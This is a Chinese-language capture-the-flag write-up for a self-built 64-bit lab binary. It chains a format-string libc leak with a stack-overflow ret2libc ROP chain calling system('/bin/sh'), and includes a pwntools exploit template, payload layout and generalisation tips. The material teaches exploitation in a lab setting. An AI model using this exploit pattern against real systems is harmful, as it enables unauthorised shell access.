# 自建 ASLR 泄漏 + ret2libc（Pwn）题解

- **题目**：Synthetic ASLR leak + ret2libc lab（自建 64 位 `aslr_lab`）
- **类型**：Pwn / 格式串 / ROP
- **难度**：D3
- **结果**：ASLR=2（开启）环境下打通，flag SHA-256 比对通过
- **考点**：格式串泄漏 libc 基址 → 栈溢出 ROP 调 `system("/bin/sh")`

---

## 1. 程序两个洞

| 洞 | 代码形态 | 效果 |
|---|---|---|
| 格式串 | `printf(buf)` | `%23$p` 泄漏 libc 地址 |
| 栈溢出 | `read(0, buf, 256)`，buf 仅 128B | 返回偏移 0x88 可盖 ret |

---

## 2. 利用步骤

**第一步：泄 libc 基址**

```
%23$p   →  0x75f90e02a1ca
libc_base = leak - 0x2a1ca = 0x75f90e000000
```

偏移 `0x2a1ca` 是本地 libc 里某个稳定函数（如 `__libc_start_main` 相关）的固定距离，先在本地量好。

**第二步：ROP 调 system**

溢出 payload（128B 缓冲，0x88 处是返回地址）：

```
padding(0x88)
ret                  # 栈对齐（x64 ABI 要求 16 字节对齐）
pop rdi ; ret        # rdi = 第一个参数
CMD_ADDR             # 命令字符串地址
system               # libc system
```

`read` 进来的数据里同时放命令字符串，`CMD_ADDR` 指向它即可。

---

## 3. 模板要点（x64 ret2libc 通用）

```python
from pwn import *
# p = remote(...) 或 process('./aslr_lab')
p.sendlineafter(b'> ', b'%23$p')
libc_base = int(p.recvline(), 16) - 0x2a1ca
system = libc_base + libc.symbols['system']
pop_rdi = libc_base + POP_RDI_OFFSET
payload = b'A'*0x88 + p64(ret) + p64(pop_rdi) + p64(cmd_addr) + p64(system)
p.sendline(payload)
```

---

## 4. 生僻词/缩写

| 生僻词 | 含义 |
|---|---|
| ASLR | 地址空间布局随机化，基址每次启动变 |
| ret2libc | 返回到 libc 现成函数（如 system），不用自己 shellcode |
| ROP | Return-Oriented Programming，串起短 gadget 完成任意逻辑 |
| pop rdi ; ret | 把栈上值弹进 rdi（x64 第一个参数寄存器）的 gadget |
| libc base | libc 映射的起始地址，加符号偏移即函数真址 |
| ABI | 应用二进制接口，规定调用约定/栈对齐等 |
| pwntools | Python PWN 框架，`p64/u64/ELF/ROP` 一把梭 |

---

## 5. 举一反三

1. **格式串不止泄 libc**：`%p` 链可以泄栈、泄 canary、泄 PIE 基址，是绕 ASLR 的万能起手。
2. **对齐别忘**：x64 上 `ret` 到 `system` 前多垫一个 `ret` gadget，否则 `movaps` 段错误。
3. **参数放哪**：命令串可放 bss（固定地址）或溢出数据里（用泄漏的栈地址算），二选一。
